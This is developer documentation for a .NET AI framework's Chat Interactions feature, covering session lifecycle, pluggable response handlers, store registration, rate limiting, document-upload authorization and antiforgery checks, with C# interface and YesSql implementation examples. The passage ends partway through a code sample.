---
sidebar_label: Chat
sidebar_position: 5
title: Chat Interactions
description: Chat session management, interaction handlers, and response routing for conversational AI experiences.
---

# Chat Interactions

> Manages chat sessions, routes responses through pluggable handlers, and tracks interaction history.

If you want the easiest playground-style UI for a new host, start here after you have one provider connection and one deployment configured. Unlike AI Chat, Chat Interactions do not require an AI Profile to get started.

:::note
The prompt security layer documented in [Prompt Security](./prompt-security.md) is designed for **AI Profile-based chat**. Chat Interactions remain intentionally operator-controlled and do not enable that profile security layer by default.
:::

## Quick Start

```csharp
builder.Services.AddCrestAppsCore(crestApps => crestApps
    .AddAISuite(ai => ai
        .AddOpenAI()
        .AddChatInteractions(chatInteractions => chatInteractions
            .ConfigureVisitorIdentity(options =>
            {
                options.RemoteAddressMode = RemoteAddressStorageMode.Hashed;
            })
            .ConfigureChatRateLimiting(options =>
            {
                options.AnonymousSessionStartPartitions =
                    ChatRateLimitPartition.Visitor |
                    ChatRateLimitPartition.NetworkAddress;
            })
            .AddEntityCoreStores()
        )
    )
    .AddEntityCoreSqliteDataStore("Data Source=app.db")
);
```

By default, connections are discovered from `CrestApps:AI:Connections` and deployments are discovered from `CrestApps:AI:Deployments`. Connection-based deployments can reference a shared `ConnectionName`, while contained-connection deployments can embed provider-specific settings directly in the deployment entry.

The chat builder also exposes options-pattern hooks for visitor identity and rate-limit partitioning. Use `ConfigureVisitorIdentity(...)` to keep the default privacy-first hashed remote-address behavior, opt into plain-text remote-address storage when your host needs operator-managed IP controls, or encrypt remote addresses at rest with ASP.NET Core Data Protection while still using a hash for throttling. Use `ConfigureChatRateLimiting(...)` to adjust which keys participate in message and session-start throttling without replacing the built-in limiter.

By default, the framework reduces anonymous widget spam in three ways before you add a CAPTCHA or challenge provider:

1. It issues a stable first-party visitor cookie so anonymous usage can be tracked across multiple sessions instead of treating every session as a new visitor.
2. It rate-limits prompt traffic per visitor, with optional network-address participation and session/connection fallbacks.
3. It rate-limits anonymous session starts separately, so robots cannot bypass prompt limits by creating fresh sessions repeatedly.

For AI Profile-based chat, `AIProfileMetadata.InitialPrompt` is now persisted lazily. The framework does not save the initial assistant prompt or create a widget session on page load by default. Instead, the session and the initial prompt are committed when the first real user prompt arrives, which avoids inflating analytics with empty sessions.

### Store work during a chat turn

The chat hubs (`AIChatHubCore` and `ChatInteractionHubBase`) do not keep a store connection or transaction open while
a model runs. A turn waits on the model for seconds, or for minutes when the provider throttles, and a YesSql session or
a `DbContext` keeps its connection, and the transaction a flush opened, until it commits. Held for that time, the
connections drain the pool for every other request.

So a turn commits through `IStoreCommitter` at these points:

1. **Before the model runs**: the user's message, the session (or the interaction's new title) and a new session are
   committed. A generated session title is created after this commit.
2. **Before the answer streams**: the reads the response handler made to build its context are released.
3. **After the answer**: the answer and the session are committed before the session handlers run, because data
   extraction and post-session tasks can call a model. What the handlers change is saved and committed after them.
4. **After the turn**: the tokens the turn's AI calls used are added to the session metrics once, and committed.
   During a text turn, `DefaultAICompletionUsageService` gives them to `AIChatSessionTokenUsageCollector.Current`
   instead of updating the metrics after every call.

A commit detaches what the store read before it: a YesSql session clears its identity map, so updating a document read
before the commit inserts a second one. The hubs follow these rules, and so must code that runs during a turn:

- The session managers save a session read before a commit onto the stored session, so `IAIChatSessionManager.SaveAsync`
  is safe at any point.
- A catalog entry (for example a `ChatInteraction` or a prompt) is read again before it is updated.
- A handler that changes the turn's `ChatInteraction` sets the
  `AICompletionContextKeys.SaveInteractionAfterTurn` invocation item to `true` when the item is present, instead of
  saving the interaction. The hub then reads the interaction again after the answer and saves its changed properties.
  The conversation memory handler works this way.

The check of a complete answer (`ValidateOutputAsync`) gets the caller's cancellation token: a check that waits on a
throttled guardrail model stops when the caller leaves, and an answer that was not checked is not saved. Once the check
passes, a **Stop** click still saves the answer.

When you are ready to turn an ad hoc interaction into a reusable runtime contract, move that setup into an [AI Profile](./ai-profiles.md).

### Registering Chat Interaction Stores

The chat interactions feature requires stores for `ChatInteraction` and `IChatInteractionPromptStore`. Register stores directly on the chat interactions builder:

**Entity Framework Core (via builder):**

```csharp
.AddChatInteractions(chatInteractions => chatInteractions
    .AddEntityCoreStores()
)
```

**YesSql (via builder):**

```csharp
.AddChatInteractions(chatInteractions => chatInteractions
    .AddYesSqlStores()
)
```

Both register an `ICatalog<ChatInteraction>` and `IChatInteractionPromptStore` implementation. See [Data Storage](data-storage.md) for the full per-feature store reference.

## Problem & Solution

A chat experience involves more than sending messages to an LLM:

- **Sessions** must be created, tracked, and eventually closed
- **History** needs to be persisted so users can resume conversations
- **Routing** determines whether a message goes to an AI orchestrator, a live agent, or an external webhook
- **Interactions** are discrete conversation units within a session that can be transferred between handlers

The chat system provides all of this with a pluggable handler architecture.

In the MVC sample, Chat Interactions now reserve automatic spoken playback for **active conversation mode** only. Typed prompts and microphone dictation still produce normal streamed text responses, but they no longer auto-read the assistant reply unless the user explicitly started the live two-way conversation flow.

Both the MVC and Blazor sample hosts now render `[doc:n]` citations as superscript markers in assistant responses and show the resolved document references as clickable links directly below the cited message. When a citation points to an attached AI document, the reference link now downloads that file from the server after the host registers both `AddReferenceDownloads()` on the document-processing builder and `AddDownloadAIDocumentEndpoint()` on the endpoint route builder.

If a host needs to merge preemptive-RAG references with tool-generated references during streaming, `AddCoreAIChatInteractions()` now registers `CitationReferenceCollector` plus `CompositeAIReferenceLinkResolver` so the host can reuse the shared citation-merging logic instead of duplicating it per UI project.

## Services Registered by `AddCoreAIChatInteractions()`

| Service | Implementation | Lifetime | Purpose |
|---------|---------------|----------|---------|
| `ChatInteractionCompletionContextBuilderHandler` | — | Scoped | Enriches completion context with chat history |
| `ChatInteractionEntryHandler` | — | Scoped | Catalog lifecycle handler for `ChatInteraction` |
| `CitationReferenceCollector` | `CitationReferenceCollector` | Scoped | Merges preemptive and tool-generated citations, resolves reference links, and tracks referenced articles |
| `DataExtractionService` | `DataExtractionService` | Scoped | Extracts configured fields from completed chat turns |
| `PostSessionProcessingService` | `PostSessionProcessingService` | Scoped | Runs AI-powered post-session tasks and evaluations |
| `AIChatSessionCloseCycleService` | `AIChatSessionCloseCycleService` | Singleton | Runs one shared inactivity-close and post-close retry cycle so any host can reuse the framework logic without owning the implementation |
| `AIChatSessionCloseRunner` | `AIChatSessionCloseRunner` | Singleton | Starts the shared session-close cycle on startup and then every 5 minutes through reusable `StartAsync` / `StopAsync` methods |
| `AIChatSessionCloseBackgroundService` | `AIChatSessionCloseBackgroundService` | Singleton (`IHostedService`) | Thin default hosted wrapper that delegates to `AIChatSessionCloseRunner` |
| `DataExtractionChatSessionHandler` | — | Scoped | Runs shared extraction and closes sessions on natural farewells |
| `PostSessionProcessingChatSessionHandler` | — | Scoped | Triggers the shared post-close processor when a session closes |

:::info
The chat system also registers embedded templates from the `CrestApps.Core.AI.Chat` assembly for system prompts.
:::

## Core Concepts

### Chat Session (`AIChatSession`)

A session represents a conversation between a user and the AI system. It has:

- **Status** — Active, Closed, Expired
- **ResponseHandlerName** — Which handler processes messages (e.g., `"ai"`, `"genesys"`)
- **Attached documents** — Files uploaded for RAG processing
- **Metadata** — Custom key-value data

### Chat Interaction (`ChatInteraction`)

An interaction is a unit of conversation within a session. When a response handler transfers the conversation (e.g., from AI to a live agent), a new interaction is created while the session continues.

### Response Handler

A pluggable component that decides how to process a chat message. The default handler (`AIChatResponseHandler`) routes through the AI orchestrator. Custom handlers can route to external systems like Genesys, Twilio Flex, or custom webhooks.

## Key Interfaces

### `IChatResponseHandler`

Implement this to create a custom response routing strategy.

```csharp
public interface IChatResponseHandler
{
    string Name { get; }

    Task<ChatResponseHandlerResult> HandleAsync(
        ChatResponseHandlerContext context,
        CancellationToken cancellationToken = default);
}
```

The `Name` property identifies the handler. It is stored on the session or interaction so the system knows which handler to use for subsequent messages.

See [Response Handlers](./response-handlers.md) for detailed implementation guidance.

### `IChatResponseHandlerResolver`

Resolves a handler by name at runtime.

```csharp
public interface IChatResponseHandlerResolver
{
    IChatResponseHandler Resolve(string name);
}
```

### `ICatalogEntryHandler<ChatInteraction>`

React to chat interaction lifecycle events (creating, created, updating, etc.).

```csharp
public sealed class MyChatInteractionHandler : CatalogEntryHandlerBase<ChatInteraction>
{
    public override Task CreatedAsync(CreatedContext<ChatInteraction> context)
    {
        // React to new interaction
    }
}
```

### `IAIConnectionSelectionFilter`

A chat interaction's user picks the MCP and A2A connections it uses. The ids the client sends are not trusted: when the
settings are saved, a posted id is added only when the filters keep it (see
[Saving a picker's selection](#saving-a-pickers-selection)), and the stored ones are filtered again each time a
completion context is built, so a made-up id, or one of a connection deleted since, never reaches the tools.

The MCP and A2A client features each register a filter that keeps the connections that exist and that the caller of the
request may use: the `IAIToolAccessGate` must offer the caller the connection's rule. For MCP, that is the connection's
own rule or the override of any one of its tools, since an override may open one tool wider than its connection (the
tool registry then offers that caller that tool alone). Nothing is asked of the remote server, so a made-up id never
makes the application call a server with a connection's stored credentials for a caller who may not use it. Without a
registered `IAIToolAccessGate` the filters keep no connection. When a feature is off, or no filter handles a kind of
connection, no id of that kind is kept. Register your own filter to restrict the selection further, for example by the
current user:

```csharp
public sealed class MyMcpConnectionFilter : IAIConnectionSelectionFilter
{
    private readonly IUserAccessor _userAccessor;

    public MyMcpConnectionFilter(IUserAccessor userAccessor)
    {
        _userAccessor = userAccessor;
    }

    public string ConnectionType => AIConnectionSelectionTypes.Mcp;

    public ValueTask<IReadOnlyCollection<string>> FilterAsync(
        IReadOnlyCollection<string> connectionIds,
        CancellationToken cancellationToken = default)
    {
        var allowed = connectionIds
            .Where(id => MayUse(_userAccessor.User, id))
            .ToArray();

        return ValueTask.FromResult<IReadOnlyCollection<string>>(allowed);
    }
}

services.TryAddEnumerable(ServiceDescriptor.Scoped<IAIConnectionSelectionFilter, MyMcpConnectionFilter>());
```

Every filter of a kind runs; an id is kept only when all of them keep it.

### Saving a picker's selection

`AIToolPickerSelection` (in `CrestApps.Core.AI`, namespace `CrestApps.Core.AI.Tooling`) applies what a user posts from a
picker of tools, agents or connections to what is already saved, by one rule. `ChatInteractionHubBase.SaveSettings` uses
it, and so do the pages of the MVC and Blazor sample hosts that create a chat interaction (a new interaction has nothing
saved, so only what the user may pick is kept).

The posted selection replaces the saved one only for the values the user may pick. A value the user may not pick keeps
its saved state: it stays when it was saved, whether or not it was posted, and it is never added. A user can neither add a
value they may not pick, by posting its name, nor remove one that someone with more access chose, by saving a picker that
does not show it. The access gate still decides each offer and call when the interaction runs.

| Method | What the user may pick |
| --- | --- |
| `ApplyToolNamesAsync` | A registered, selectable tool that `IAIToolAccessEvaluator` lets the user pick, by its name or an alias that carries access. Names saved or posted under an alias are stored under the tool's current name. Without an evaluator, no tool is pickable: the saved tools are kept, none is added, and a warning is written to the `logger` given |
| `ApplyAgentNamesAsync` | A user-selectable agent (`IsUserSelectableAgent()`), the agents the pickers list, that the access gate offers to the caller of the request (`IServiceProvider.IsAIToolOfferedAsync(AIToolAccessSubject.ForAgentProfile(agent))`, the caller being the principal of `IUserAccessor`). Whether the agent's own tools are offered does not matter. A host that runs it outside an HTTP request, such as a Blazor circuit event, begins an `IUserAccessor` scope for the signed-in user first |
| `ApplyConnectionIdsAsync` | A connection every `IAIConnectionSelectionFilter` of its kind keeps; none when no filter handles the kind |
| `Apply` | Whatever the given `isPickable` function accepts, for a picker of your own |

The result keeps the saved values in their saved order, followed by the newly picked values in their posted order, without
empty values or duplicates. The hub reads the saved selection before any `IChatInteractionSettingsHandler` runs, so a
handler that changes the selection cannot change what is kept.

### Chat document authorization

The shared document endpoints use standard ASP.NET Core resource authorization through `IAuthorizationService`.

Hosts register `IAuthorizationHandler` implementations for:

- `AIChatDocumentOperations.ManageDocuments` on `ChatInteraction`
- `AIChatDocumentOperations.ManageDocuments` on `AIChatSessionDocumentAuthorizationContext`

`AIChatSessionDocumentAuthorizationContext` carries both the `AIProfile` and `AIChatSession`, so hosts can apply different rules for admin-managed interaction documents versus end-user session uploads without introducing a separate chat-specific authorization abstraction.

### `IAIChatDocumentEventHandler`

Implement this hook when uploaded or removed chat documents need additional side effects such as indexing chunks, persisting original files, or cleaning up external stores.

```csharp
public interface IAIChatDocumentEventHandler
{
    Task UploadedAsync(AIChatDocumentUploadContext context, CancellationToken cancellationToken = default);

    Task RemovedAsync(AIChatDocumentRemoveContext context, CancellationToken cancellationToken = default);
}
```

## Session Lifecycle

A chat session moves through a well-defined lifecycle:

```text
NewAsync()          SaveAsync()         (inactivity / explicit close)
    │                   │                          │
    ▼                   ▼                          ▼
 ┌────────┐       ┌────────┐                ┌────────┐
 │ Active │──────▶│ Active │───────────────▶│ Closed │
 └────────┘       └────────┘                └────────┘
   Created       LastActivityUtc updated     ClosedAtUtc set
```

| Stage | What Happens |
|-------|-------------|
| **Creation** | `IAIChatSessionManager.NewAsync()` allocates a new `AIChatSession`, assigns a `SessionId`, sets `Status = Active`, records `CreatedUtc`, and associates it with the profile and user. Anonymous browser sessions now receive a stable first-party visitor-backed `ClientId` so analytics and throttling can span multiple sessions from the same visitor. |
| **Active Use** | Every user message updates `LastActivityUtc`. Prompts are appended via `IAIChatSessionPromptStore`. Documents may be attached to `session.Documents`. |
| **Interaction Transfer** | If a response handler transfers the conversation (e.g., AI → live agent), a new `ChatInteraction` is created while the session continues. The session's `ResponseHandlerName` updates to the new handler. |
| **Closure** | The session status changes to `Closed` and `ClosedAtUtc` is recorded. The shared post-close processor updates extraction state, post-session task results, resolution analysis, and conversion-goal evaluation so hosts reuse the same runtime behavior. |
| **Deletion** | `DeleteAsync()` removes the session and its associated prompts. `DeleteAllAsync()` removes all sessions for a given profile and user. |

:::info
`AddCoreAIChatSessionProcessing()` now registers the shared `AIChatSessionCloseCycleService`, reusable `AIChatSessionCloseRunner`, and the default hosted wrapper `AIChatSessionCloseBackgroundService`, so any host that enables the standard AI chat session pipeline and registers AI chat session stores gets the same inactivity-closing and post-close retry behavior without adding a host-specific worker. Hosts that use a different scheduling system can call the runner or one-cycle service directly instead of reimplementing the framework logic. The default runner starts immediately and then runs every 5 minutes.
:::

### Key Properties of `AIChatSession`

| Property | Type | Description |
|----------|------|-------------|
| `SessionId` | `string` | Unique session identifier |
| `ProfileId` | `string` | Associated AI profile |
| `Title` | `string` | Human-readable title (often AI-generated after the first exchange) |
| `UserId` | `string` | Authenticated user who owns the session |
| `ClientId` | `string` | Stable anonymous visitor identifier (used when `UserId` is null) |
| `Status` | `ChatSessionStatus` | `Active`, `Closed`, etc. |
| `ResponseHandlerName` | `string` | Which `IChatResponseHandler` processes messages |
| `Documents` | `List<ChatDocumentInfo>` | Uploaded files for RAG processing |
| `CreatedUtc` | `DateTime` | When the session started |
| `LastActivityUtc` | `DateTime` | Last message timestamp |
| `ClosedAtUtc` | `DateTime?` | When the session was closed |
| `ExtractedData` | `Dictionary<string, ExtractedFieldState>` | Extracted conversation fields |
| `PostSessionProcessingStatus` | `PostSessionProcessingStatus` | Status of post-session tasks |

Each `PostSessionResults` entry now keeps `AttemptHistory` for failed or incomplete retries, and `ProcessedAtUtc` is only populated once the task reaches a terminal success or final failure state. Pending retries keep their last attempt details in history instead of surfacing a default timestamp. Post-session tool resolution also honors task-scoped `PostSessionTask.ToolNames` and `PostSessionTask.ToolInstanceNames` in addition to profile-level post-session tool configuration, and post-close retries default to 5 attempts before the task is treated as terminally failed.

Parameterized AI tool instances can also be invoked during post-session analysis alongside regular tools. Configure them at the profile level through `AIProfilePostSessionSettings.ToolInstanceNames`, per task through `PostSessionTask.ToolInstanceNames`, or both; the two sets are merged. Configuring only tool instances is enough to enable the tool-driven post-session path, so no regular tool names are required. In the MVC and Blazor sample hosts, the per-task selection is exposed on the **Capabilities** tab of each post-session task, next to the AI tools picker.

Hosts can override that retry cap through the shared `AIChatSessionProcessingOptions.MaxPostCloseAttempts` site setting. The MVC admin settings page surfaces the same value as **Max post-close attempts**, and the shared processor reads it through `IOptionsMonitor<>` so both the default hosted runner and custom schedulers honor the same limit.

When the model returns valid structured JSON with an empty `tasks` array, the framework now records that as an explicit post-session failure instead of a misleading JSON-parse error. If the tool-enabled response returns invalid task entries such as empty names or values, the framework now runs a structured recovery pass and, when no tool calls actually happened, retries the same work through the structured no-tools path before treating the attempt as failed. The shared post-session prompts also require one result per configured task, even when the task decides not to call a tool.

When the no-tools structured output path receives a successful (HTTP 200) response that cannot be parsed into structured task results — for example an empty completion, a safety refusal, a truncated response, or free-form prose instead of JSON — the framework now records an explicit `Failed` result with a diagnostic message and logs the unparseable response at `Warning` (including a preview of the raw AI response). Previously this was swallowed as a missing result, which caused the task to consume every retry attempt before the whole post-close cycle was marked failed. Additionally, the framework no longer issues a post-session AI request when there is no meaningful user content to evaluate; sessions whose user prompts are empty, whitespace-only, or system-generated are skipped so a real AI call is only made when there is something to analyze.

### Extracted Data Reporting Snapshots

The framework now exposes `IAIChatSessionExtractedDataStore` for querying extracted-data reporting snapshots and ships a default `IAIChatSessionExtractedDataRecorder` that writes to that store whenever extraction produces new values or a session naturally closes.

```csharp
public interface IAIChatSessionExtractedDataStore
{
    Task SaveAsync(
        AIChatSessionExtractedDataRecord record,
        CancellationToken cancellationToken = default);

    Task<bool> DeleteAsync(
        string sessionId,
        CancellationToken cancellationToken = default);

    Task<IReadOnlyList<AIChatSessionExtractedDataRecord>> GetAsync(
        string profileId,
        DateTime? startDateUtc,
        DateTime? endDateUtc,
        CancellationToken cancellationToken = default);
}
```

When you register chat session stores with YesSql or EntityCore, the extracted-data store and default recorder are registered automatically as part of the chat feature extensions. Hosts can still add additional `IAIChatSessionExtractedDataRecorder` implementations for custom side effects, but they no longer need to implement snapshot persistence just to power extracted-data reports.

## Session Management

The framework defines `IAIChatSessionManager` for session CRUD. **You must provide an implementation** since session storage is application-specific. The MVC example uses a YesSql-backed implementation:

```csharp
builder.Services.AddScoped<IAIChatSessionManager, YesSqlAIChatSessionManager>();
builder.Services.AddScoped<IAIChatSessionPromptStore, YesSqlAIChatSessionPromptStore>();
```

The MVC sample also registers an `AIChatSessionCloseBackgroundService` that runs every 5 minutes, closes inactive sessions, retries pending post-close processing, and keeps analytics / extracted-data reporting records aligned with the final session state.

## Shared document endpoints

The framework now ships reusable minimal API extensions for chat document uploads and removals:

```csharp
app.AddUploadChatInteractionDocumentEndpoint();
app.AddRemoveChatInteractionDocumentEndpoint();
app.AddUploadChatSessionDocumentEndpoint();
app.AddRemoveChatSessionDocumentEndpoint();
```

The built-in document endpoints commit staged store writes before returning so uploaded files, removed files, and updated document metadata persist across reloads. When you build your own minimal APIs on top of the same store abstractions, apply `StoreCommitterEndpointFilter` or call `IStoreCommitter.CommitAsync()` explicitly before returning.

Each `Add*Endpoint()` method returns the endpoint's `RouteHandlerBuilder`, so a host can add its own endpoint filters or
metadata. Because the return type is no longer the route builder, call each method on `app` as above instead of
chaining them.

The session upload endpoint is safe to expose to signed-in users and anonymous visitors:

- it authorizes the caller (`AIChatDocumentOperations.ManageDocuments`) before it creates or saves a session, and a
  session id that does not exist, or that another user owns, is treated as no session at all
- an upload that starts a session is counted by the same session-start limiter as the chat hub (`IChatSessionStartRateLimiter`)
  and answers `429` when the caller started too many
- a session holds at most `ChatDocumentsOptions.MaxDocumentsPerSession` documents (default `20`; `0` disables the limit),
  and files past it come back in the `failed` list
- the four upload and remove endpoints run `CookieAuthenticationAntiforgeryEndpointFilter`, which validates the
  antiforgery token (the `RequestVerificationToken` header or form field) of a request whose credential the browser
  attaches by itself. It exempts only identities from the schemes in
  `AntiforgeryEndpointFilterOptions.NonCookieAuthenticationTypes` (`Bearer`, `Api`, `ApiKey`, `OpenIddict.Validation.AspNetCore`;
  add the one your API scheme produces); an `Authorization` header exempts nothing. An anonymous request carrying the
  visitor cookie is validated too, and an anonymous request without it needs no token. `AddCoreAIDocumentProcessing`
  registers `AddAntiforgery()`.
- the remove endpoint and the document download endpoints check that the caller owns the session whose documents they
  touch, as upload does, and answer `404` for someone else's. A signed-in caller owns a session stamped with their
  name identifier or their name. Uploads to one session run one at a time inside the process, so the cap holds under
  parallel uploads; across several instances, use a store that checks concurrency or sticky routing.

The vendored `ai-chat.js` and `chat-interaction.js` send the token for you. They read it from the chat config's
`antiforgeryToken`, else from `<meta name="RequestVerificationToken" content="...">`, else from the hidden
`__RequestVerificationToken` field of a form on the page. Put the token on the page when users sign in with cookies:

```cshtml
@inject Microsoft.AspNetCore.Antiforgery.IAntiforgery Antiforgery

<meta name="RequestVerificationToken" content="@Antiforgery.GetAndStoreTokens(Context).RequestToken" />
```

These endpoints:

- process files through `IAIDocumentProcessingService`
- persist `AIDocument` and `AIDocumentChunk` records through the configured stores
- update `ChatInteraction.Documents` or `AIChatSession.Documents`
- authorize upload and remove operations through `IAuthorizationService`
- invoke `IAIChatDocumentEventHandler` so the host can index chunks or save original files

Session uploads are also gated by `AIProfileSessionDocumentsMetadata.AllowSessionDocuments`, which keeps profile-level session upload behavior explicit.

### `IAIChatSessionManager` Interface

```csharp
public interface IAIChatSessionManager
{
    Task<AIChatSession> FindByIdAsync(string id);
    Task<AIChatSession> FindAsync(string id);
    Task<AIChatSessionResult> PageAsync(int page, int pageSize, AIChatSessionQueryContext context = null);
    Task<AIChatSession> NewAsync(AIProfile profile, NewAIChatSessionContext context);
    Task SaveAsync(AIChatSession chatSession);
    Task<bool> DeleteAsync(string sessionId);
    Task<int> DeleteAllAsync(string profileId);
}
```

| Method | Purpose |
|--------|---------|
| `FindByIdAsync` | Retrieves a session by ID (no ownership check) |
| `FindAsync` | Retrieves a session by ID with ownership verification |
| `PageAsync` | Paginated listing with optional query filters |
| `NewAsync` | Creates a new session for a profile |
| `SaveAsync` | Persists changes to a session |
| `DeleteAsync` | Deletes a single session by ID |
| `DeleteAllAsync` | Deletes all sessions for a profile and current user |

### Implementing `IAIChatSessionManager` (YesSql Example)

Below is a simplified YesSql-based implementation following the pattern used in the MVC sample:

```csharp
public sealed class YesSqlAIChatSessionManager : IAIChatSessionManager
{
    private readonly ISession _session;
    private readonly IClock _clock;
    private readonly IHttpContextAccessor _httpContextAccessor;

    public YesSqlAIChatSessionManager(
        ISession session,
        IClock clock,
        IHttpContextAccessor httpContextAccessor)
    {
        _session = session;
        _clock = clock;
        _httpContextAccessor = httpContextAccessor;
    }

    public async Task<AIChatSession> FindByIdAsync(string id)
    {
        return await _session
            .Query<AIChatSession, AIChatSessionIndex>(x => x.SessionId == id)
            .FirstOrDefaultAsync();
    }

    public async Task<AIChatSession> FindAsync(string id)
    {
        var chatSession = await FindByIdAsync(id);

        if (chatSession == null)
        {
            return null;
        }

        // Verify ownership
        var userId = _httpContextAccessor.HttpContext?.User?.FindFirstValue(ClaimTypes.NameIdentifier);
        if (chatSession.UserId != userId)
        {
            return null;
        }

        return chatSession;
    }

    public async Task<AIChatSession> NewAsync(AIProfile profile, NewAIChatSessionContext context)
    {
        var userId = _httpContextAccessor.HttpContext?.User?.FindFirstValue(ClaimTypes.NameIdentifier);

        var chatSession = new AIChatSession
        {
            SessionId = IdGenerator.GenerateId(),
            ProfileId = profile.Id,
            UserId = userId,
            ClientId = context?.ClientId,
            Status = ChatSessionStatus.Active,
            ResponseHandlerName = profile.ResponseHandlerName ?? "ai",
            CreatedUtc = _clock.UtcNow,
            LastActivityUtc = _clock.UtcNow,
        };

        await _session.SaveAsync(chatSession);
        await _session.SaveChangesAsync();

        return chatSession;
    }

    public async Task SaveAsync(AIChatSession chatSession)
    {
        await _session.SaveAsync(chatSession);
        await _session.SaveChangesAsync();
    }

    public async Task<bool> DeleteAsync(string sessionId)
    {
        var chatSession = await FindByIdAsync(sessionId);
        if (chatSession == null)
        {
            return false;
        }

        _session.Delete(chatSession);
        await _session.SaveChangesAsync();

        return true;
    }

    public async Task<int> DeleteAllAsync(string profileId)
    {
        var userId = _httpContextAccessor.HttpContext?.User?.FindFirstValue(ClaimTypes.NameIdentifier);

        var sessions = await _session
            .Query<AIChatSession, AIChatSessionIndex>(x =>
                x.ProfileId == profileId && x.UserId == userId)
            .ListAsync();

        var count = 0;
        foreach (var session in sessions)
        {
            _session.Delete(session);
            count++;
        }

        if (count > 0)
        {
            await _session.SaveChangesAsync();
        }

        return count;
    }

    public async Task<AIChatSessionResult> PageAsync(
        int page, int pageSize, AIChatSessionQueryContext context = null)
    {
        var query = _session.Query<AIChatSession, AIChatSessionIndex>();

        if (!string.IsNullOrEmpty(context?.ProfileId))
        {
            query = query.Where(x => x.ProfileId == context.ProfileId);
        }

        var count = await query.CountAsync();
        var sessions = await query
            .OrderByDescending(x => x.LastActivityUtc)
            .Skip((page - 1) * pageSize)
            .Take(pageSize)
            .ListAsync();

        return new AIChatSessionResult
        {
            Count = count,
            Sessions = sessions.ToArray(),
        };
    }
}
```

:::tip
Use `IdGenerator.GenerateId()` (which produces 26-character IDs) for all session and prompt identifiers. Never use `Guid.NewGuid()`.
:::

### Implementing `IAIChatSessionPromptStore`

The prompt store persists the individual messages (user prompts and assistant responses) within a session. It extends `ICatalog<AIChatSessionPrompt>`.

```csharp
public interface IAIChatSessionPromptStore : ICatalog<AIChatSessionPrompt>
{
    Task<IReadOnlyList<AIChatSessionPrompt>> GetPromptsAsync(string sessionId);
    Task<IReadOnlyList<AIChatSessionPrompt>> GetPromptsBeforeAsync(string sessionId, string beforePromptId, int count, CancellationToken cancellationToken = default);
    Task<int> DeleteAllPromptsAsync(string sessionId);
    Task<int> CountAsync(string sessionId);
}
```

`GetPromptsBeforeAsync` reads the pages of a [chat that loads its history as the user scrolls up](#loading-a-long-history-in-pages). It has a default implementation that calls `GetPromptsAsync` and returns a part of it. Implement it when your store can order the prompts in the database, as the EntityCore store does, so a long session is not read whole for each page.

A YesSql implementation follows the same pattern:

```csharp
public sealed class YesSqlAIChatSessionPromptStore : IAIChatSessionPromptStore
{
    private readonly ISession _session;

    public YesSqlAIChatSessionPromptStore(ISession session)
    {
        _session = session;
    }

    public async Task<IReadOnlyList<AIChatSessionPrompt>> GetPromptsAsync(string sessionId)
    {
        var prompts = await _session
            .Query<AIChatSessionPrompt, AIChatSessionPromptIndex>(
                x => x.SessionId == sessionId)
            .OrderBy(x => x.CreatedUtc)
            .ListAsync();

        return prompts.ToArray();
    }

    public async Task<int> DeleteAllPromptsAsync(string sessionId)
    {
        var prompts = await _session
            .Query<AIChatSessionPrompt, AIChatSessionPromptIndex>(
                x => x.SessionId == sessionId)
            .ListAsync();

        var count = 0;
        foreach (var prompt in prompts)
        {
            _session.Delete(prompt);
            count++;
        }

        if (count > 0)
        {
            await _session.SaveChangesAsync();
        }

        return count;
    }

    public async Task<int> CountAsync(string sessionId)
    {
        return await _session
            .Query<AIChatSessionPrompt, AIChatSessionPromptIndex>(
                x => x.SessionId == sessionId)
            .CountAsync();
    }

    // ICatalog<T> base methods (FindByIdAsync, CreateAsync, etc.)
    // follow the same YesSql query pattern.
}
```

### Implementing `IChatInteractionPromptStore`

The interaction prompt store is similar to the session prompt store but scoped to a `ChatInteraction` rather than a session. It extends `ICatalog<ChatInteractionPrompt>`.

```csharp
public interface IChatInteractionPromptStore : ICatalog<ChatInteractionPrompt>
{
    Task<IReadOnlyCollection<ChatInteractionPrompt>> GetPromptsAsync(string chatInteractionId);
    Task<int> DeleteAllPromptsAsync(string chatInteractionId);
}
```

The implementation follows the same YesSql patterns shown above, querying against `ChatInteractionPromptIndex` with a `ChatInteractionId` predicate.

## Chat Flow Example

Here is the end-to-end flow when a user sends a message through the `AIChatHub`:

```text
1. Client sends message via SignalR
       │
       ▼
2. AIChatHub.SendMessage()
       │
       ▼
3. Session Resolution (GetOrCreateSessionAsync)
   ├── If sessionId provided → FindAsync(sessionId)
   └── If no sessionId → NewAsync(profile, context)
       │
       ▼
4. Prompt Saved (IAIChatSessionPromptStore.CreateAsync)
   └── User message stored as AIChatSessionPrompt
       │
       ▼
5. Response Handler Resolved (IChatResponseHandlerResolver)
   └── Looks up handler by session.ResponseHandlerName
       │
       ▼
6. Handler Executes (IChatResponseHandler.HandleAsync)
   ├── Default "ai" handler:
   │   ├── Builds OrchestrationContext
   │   ├── Injects conversation history
   │   ├── Runs orchestrator (tool calls, RAG, etc.)
   │   └── Returns streaming response
   └── Custom handler (e.g., "live-agent"):
       └── Routes to external system
       │
       ▼
7. Response Streamed to Client
   └── Each ChatResponseUpdate is sent via SignalR
       │
       ▼
8. Completion Finalized
   ├── Assistant response saved as AIChatSessionPrompt
   ├── Session title generated (if first exchange)
   ├── LastActivityUtc updated
   └── Citations/references collected
```

### Code Walkthrough

```csharp
// Step 1-3: The hub resolves the session
var session = !string.IsNullOrEmpty(sessionId)
    ? await sessionManager.FindAsync(sessionId)
    : await sessionManager.NewAsync(profile, new NewAIChatSessionContext { ClientId = clientId });

// Step 4: Save the user prompt
var prompt = new AIChatSessionPrompt
{
    ItemId = IdGenerator.GenerateId(),
    SessionId = session.SessionId,
    Role = ChatRole.User,
    Content = userMessage,
    CreatedUtc = clock.UtcNow,
};
await promptStore.CreateAsync(prompt);

// Step 5: Resolve the response handler
var handler = handlerResolver.Resolve(session.ResponseHandlerName);

// Step 6: Execute the handler
var handlerContext = new ChatResponseHandlerContext
{
    Session = session,
    UserMessage = userMessage,
    // ... additional context
};
var result = await handler.HandleAsync(handlerContext, cancellationToken);

// Step 7: Stream the response
if (!result.IsDeferred)
{
    await foreach (var update in result.ResponseStream)
    {
        await Clients.Caller.ReceiveMessage(update);
    }
}

// Step 8: Save assistant response, update session
session.LastActivityUtc = clock.UtcNow;
await sessionManager.SaveAsync(session);
```

### `ChatResponseHandlerResult`

The result from a handler is either **streaming** or **deferred**:

```csharp
public sealed class ChatResponseHandlerResult
{
    public bool IsDeferred { get; init; }
    public IAsyncEnumerable<ChatResponseUpdate> ResponseStream { get; init; }

    // Factory methods:
